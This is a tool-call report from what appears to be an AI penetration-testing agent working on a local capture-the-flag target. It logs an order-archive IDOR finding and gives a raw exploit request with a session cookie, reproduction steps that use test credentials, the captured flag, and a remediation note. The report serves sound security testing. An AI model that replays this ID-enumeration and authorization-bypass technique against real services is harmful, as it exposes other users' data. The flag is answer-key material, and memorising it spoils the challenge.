# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Call ID**: 3MofcBbqw6bhaz51RedcJyxjQdg
- **Identifier**: report_idor_risk

## Parameters

### Parsed Parameters (YAML)

``````````yaml
evidence: fuzz 300000-300499：receipt 仅本人订单 4 个 200（300123/300214/300327/300481），其余 401；archive 5 个 200（含越权命中 300198）。归档后 /orders_archive 出现 Ticker=FLAG 的订单 300198，其 receipt 返回 flag{8b9df79e-91eb-4f4e-8449-5e1d207a0d83}。
parameter: orderId 路径参数（/order/{id}/archive）
payload: GET /order/300198/archive
reproduction: 1) 用 test:test 登录获取会话 cookie；2) GET /order/300198/receipt 返回 401（归档前）；3) GET /order/300198/archive（300198 属于其他用户）返回 200 完成归档；4) 访问 /orders_archive 可见 Ticker 为 FLAG 的订单 300198；5) GET /order/300198/receipt 返回 200，含 flag{8b9df79e-91eb-4f4e-8449-5e1d207a0d83}。
request: "GET /order/300198/archive HTTP/1.1\r\nHost: 127.0.0.1:32769\r\nCookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw0dyw.dbxb_TJc2romI6CC-2oD_j16S0g\r\n\r\n"
response: "HTTP/1.1 200 OK\r\nServer: Apache/2.4.67 (Debian)\r\nVary: Cookie\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 6429\r\n\r\n（归档成功页面，订单 300198 被移入当前用户归档列表）"
runtime_id: 378d43ca-957b-4a34-aa81-62f55fc456de
severity: high
solution: 归档与 receipt 接口应校验订单的 creator/archiver 归属（服务端会话身份而非客户端参数）；删除首页泄露测试账号的 HTML 注释；user_id 隐藏字段不应参与会话签发。
summary: 归档操作仅校验会话有效性，未校验订单归属：任意已登录用户可对其他用户的订单 ID 调用 /order/{id}/archive 完成越权归档，归档后订单回显到自己的 /orders_archive 并可通过 /order/{id}/receipt 读取其内容，导致读取他人订单数据（含 FLAG 订单）。
target: http://127.0.0.1:32769
title: 订单归档接口水平越权 (IDOR) / Order archive IDOR
type: auth-bypass
``````````

## Execution Result Preview

``````````
RESULT:
{
  "operation": "save_risk",
  "operation_status": "completed",
  "risk_hash": "56b692df9512439acda5aaea144d31b0"
}

OBSERVATIONS:
[risk][HIGH] Order archive IDOR | Type: auth-bypass


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/4_session_20261130_378d4/task_react-http12700132769every_time_you_-3Mof1GeT/tool_calls/18_cybersecurity-risk_report_idor_risk/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/4_session_20261130_378d4/task_react-http12700132769every_time_you_-3Mof1GeT/tool_calls/18_cybersecurity-risk_report_idor_risk/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/4_session_20261130_378d4/task_react-http12700132769every_time_you_-3Mof1GeT/tool_calls/18_cybersecurity-risk_report_idor_risk/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/4_session_20261130_378d4/task_react-http12700132769every_time_you_-3Mof1GeT/tool_calls/18_cybersecurity-risk_report_idor_risk/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/4_session_20261130_378d4/task_react-http12700132769every_time_you_-3Mof1GeT/tool_calls/18_cybersecurity-risk_report_idor_risk/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/4_session_20261130_378d4/task_react-http12700132769every_time_you_-3Mof1GeT/tool_calls/18_cybersecurity-risk_report_idor_risk/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/4_session_20261130_378d4/task_react-http12700132769every_time_you_-3Mof1GeT/tool_calls/18_cybersecurity-risk_report_idor_risk/manifest.json)
